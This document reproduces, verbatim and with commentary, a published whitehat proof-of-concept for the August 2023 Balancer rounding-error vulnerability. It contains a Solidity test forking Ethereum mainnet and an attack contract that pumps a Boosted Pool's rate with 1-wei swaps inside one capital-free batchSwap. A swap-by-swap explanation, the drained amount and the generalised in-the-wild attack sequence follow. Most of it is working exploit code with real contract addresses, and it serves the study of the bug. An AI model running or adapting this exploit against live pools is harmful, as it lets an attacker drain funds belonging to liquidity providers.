Balancer — the published PoC, verbatim

Repository: immunefi-team/bugfix-reviews-pocs, branch main. Two files, quoted unmodified:
`test/Balancer/rounding-error-aug2023/BalancerPoC.sol` and
`src/Balancer/rounding-error-aug2023/AttackContract.sol`. This is the whitehat's own harness, published
by Immunefi with the bug-fix review — the rare case in this collection where the exploit is public and
runnable.

================================================================================
BalancerPoC.sol — the test
================================================================================

    // SPDX-License-Identifier: UNLICENSED
    pragma solidity ^0.8.13;

    import "@immunefi/PoC.sol";
    import "../../../src/Balancer/rounding-error-aug2023/AttackContract.sol";

    contract BalancerPoCTest is PoC {
        AttackContract public attackContract;
        IERC20[] tokens;
        address bbaDAI = 0xfa24A90A3F2bBE5FEEA92B95cD0d14Ce709649f9;

        function setUp() public {
            // Fork from specified block chain at block
            vm.createSelectFork("https://rpc.ankr.com/eth", 17893427);

            // Deploy attack contract
            attackContract = new AttackContract();

            // Tokens to track during snapshotting
            // e.g. tokens.push(EthereumTokens.USDC);
            tokens.push(IERC20(bbaDAI));
            tokens.push(EthereumTokens.DAI);

            setAlias(address(attackContract), "Attacker");

            console.log("\n>>> Initial conditions");
        }

        function testPoolWithNoWrappedToken() public snapshot(address(attackContract), tokens) {
            // no initial funds required
            console.log("Balancer aDAI rate before:", ComposableStablePool(bbaDAI).getRate());
            for (int256 i = 0; i < 500; i++) {
                attackContract.swapDecrease(bbaDAI);
            }
            console.log("Balancer aDAI rate after: ", ComposableStablePool(bbaDAI).getRate());
        }
    }

Read the second line of the test body: *"no initial funds required"*. The attack contract is funded
with nothing; every token it moves is borrowed inside the same call and returned at the end.

================================================================================
AttackContract.sol — the payload
================================================================================

    contract AttackContract is PoC {
        address vault = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

        …

        function getParameters(
            address pool,
            address asset,
            address wrappedToken,
            Vault.FundManagement memory funds,
            address[] memory assets,
            int256[] memory,
            /**
             * limits
             **/
            uint256 steps
        ) public returns (Vault.BatchSwapStep[] memory) {
            bytes32 poolId = ComposableStablePool(pool).getPoolId();
            // To generalize the exploit, we need to get everything into one batchSwap
            // First step, if there's no enough wrapped token in the pool, we want to
            // swap "to" the bpt token "from" wrapped token. In this case, we don't need
            // to interact with the wrapped token itself.
            // Vault.BatchSwapStep[] memory swaps = new Vault.BatchSwapStep[](0);

            uint256 wrappedTokenBalance = getTokenBalance(pool, wrappedToken);
            uint256 newWrappedTokenBalance;
            if (wrappedTokenBalance < 1 ether) {
                Vault.BatchSwapStep[] memory _swaps = new Vault.BatchSwapStep[](1);
                _swaps[0] =
                    Vault.BatchSwapStep({poolId: poolId, assetInIndex: 2, assetOutIndex: 0, amount: 1 ether, userData: ""});
                int256[] memory output = Vault(vault).queryBatchSwap(uint8(Vault.SwapKind.GIVEN_OUT), _swaps, assets, funds);
                newWrappedTokenBalance = uint256(output[2]);
            }
            uint256 assetTokenBalance = getTokenBalance(pool, asset);

            Vault.BatchSwapStep[] memory swaps = new Vault.BatchSwapStep[](steps + 5);

            swaps[0] = Vault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: 2,
                assetOutIndex: 0,
                amount: 1 ether, // assume no lower targets
                userData: ""
            });

            swaps[1] = Vault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: 0,
                assetOutIndex: 1,
                amount: assetTokenBalance, // assume no lower targets
                userData: ""
            });

            swaps[2] = Vault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: 0,
                assetOutIndex: 2,
                amount: newWrappedTokenBalance - steps * 20, // assume no lower targets
                userData: ""
            });

            for (uint256 i = 0; i < steps; i++) {
                swaps[i + 3] =
                    Vault.BatchSwapStep({poolId: poolId, assetInIndex: 1, assetOutIndex: 2, amount: 1, userData: ""});
            }

            swaps[steps + 3] = Vault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: 1,
                assetOutIndex: 0,
                amount: getVirtualSupply(pool),
                userData: ""
            });

            swaps[steps + 4] =
                Vault.BatchSwapStep({poolId: poolId, assetInIndex: 1, assetOutIndex: 2, amount: steps * 19, userData: ""});

            return swaps;
        }

        function getTokenBalance(address pool, address token) public view returns (uint256 balance) {
            bytes32 poolId = ComposableStablePool(pool).getPoolId();
            (address[] memory tokens, uint256[] memory balances,) = Vault(vault).getPoolTokens(poolId);
            for (uint256 i = 0; i < tokens.length; i++) {
                if (tokens[i] == token) {
                    return balances[i];
                }
            }
        }

        function getVirtualSupply(address pool) public view returns (uint256) {
            uint256 totalSupply = IERC20(pool).totalSupply();
            bytes32 poolId = ComposableStablePool(pool).getPoolId();
            (address[] memory tokens, uint256[] memory balances,) = Vault(vault).getPoolTokens(poolId);

            for (uint256 i = 0; i < tokens.length; i++) {
                if (tokens[i] == pool) {
                    return totalSupply - balances[i];
                }
            }
            return 0;
        }

        function swapDecrease(address pool) public {
            address wrappedToken = AaveLinearPool(pool).getWrappedToken();
            address asset = AaveLinearPool(pool).getMainToken();

            Vault.FundManagement memory funds;
            address[] memory assets = new address[](3);
            int256[] memory limits = new int256[](3);
            {
                funds.sender = address(this);
                funds.fromInternalBalance = false;
                funds.recipient = address(this);
                funds.toInternalBalance = false;

                assets[0] = pool;
                assets[1] = asset;
                assets[2] = wrappedToken;

                limits[0] = 2 ** 128;
                limits[1] = 2 ** 128;
                limits[2] = 2 ** 128;
            }

            uint256 steps = 20;
            Vault.BatchSwapStep[] memory swaps = getParameters(pool, asset, wrappedToken, funds, assets, limits, steps);

            Vault(vault).batchSwap(Vault.SwapKind.GIVEN_OUT, swaps, assets, funds, limits, block.timestamp);
        }
    }

================================================================================
What the code is doing, swap by swap
================================================================================

  assets   [0] = the pool's own BPT, [1] = main token (DAI), [2] = wrapped token (waDAI)

  swap 0   BPT in, wrapped out — the first withdrawal from the pool's BPT holding, which starts
           shrinking the virtual supply
  swap 1   BPT in, main out — as much as the pool holds, pushing main towards zero
  swap 2   BPT in, wrapped out — all but `steps * 20` wei, leaving dust to be ground
  loop     `steps` swaps of **1 wei** wrapped-in / main-out. Each one asks for a main-token output of
           dust; `_downscaleDown` returns 0, so nothing leaves the pool, while the BPT leg still
           credits the pool's balance. This is the rate pump
  swap N+3 main in, BPT out, for exactly `getVirtualSupply(pool)` — drive the virtual supply to zero
  swap N+4 main in, wrapped out, `steps * 19` wei — the leftover dust, collected

Every step settles at the end: `batchSwap` takes no money up front and the Vault checks the net
position. That is why the contract needs no capital, and why the whole sequence is one transaction.

================================================================================
What it demonstrates
================================================================================

  The Immunefi review's figure: the simplified PoC drains **320,891 DAI** from `bb-a-DAI`
  (`0xfa24A90A3F2bBE5FEEA92B95cD0d14Ce709649f9`) at block **17,893,427** in a single transaction, with
  no starting capital, by calling `swapDecrease` 500 times.

  The test logs the pool's `getRate()` before and after, which is the point: the code does not exploit
  a stale price or a missing access check. It walks a rounding rule until the pool's own reported rate
  is a number the attacker chose, and then trades against it.

================================================================================
The generalised attack, as reported to Balancer
================================================================================

    1. flash swap BPT for main and wrapped, taking both balances near zero
    2. many GIVEN_OUT swaps between main and wrapped, where `_downscaleDown` returns 0 — the output is
       nothing, the input is still accounted, and `rate = balance / supply` moves
    3. repay the flash-swapped BPT at the manipulated rate, or (in the wild) trade the inflated
       constituent BPT into the parent Composable Stable Pool while its cached rate is wrong
    4. drive virtual supply to zero and let the initialisation branch price the repayment at ~1:1

In the wild on 2023-08-27 the same arithmetic ran in both directions (`GIVEN_IN` and `GIVEN_OUT`), on
pools Balancer could not pause. SlowMist's trace of one transaction: 300,000 USDC flash loan from Aave,
~94,508 USDC spent, ~59,964 bb-a-USDC + 68,201 bb-a-DAI + 74,280 bb-a-USDT received, exit to
underlying, repay, **~108,843 USD** profit. Balancer and Beethoven X together: ~$2.12M.
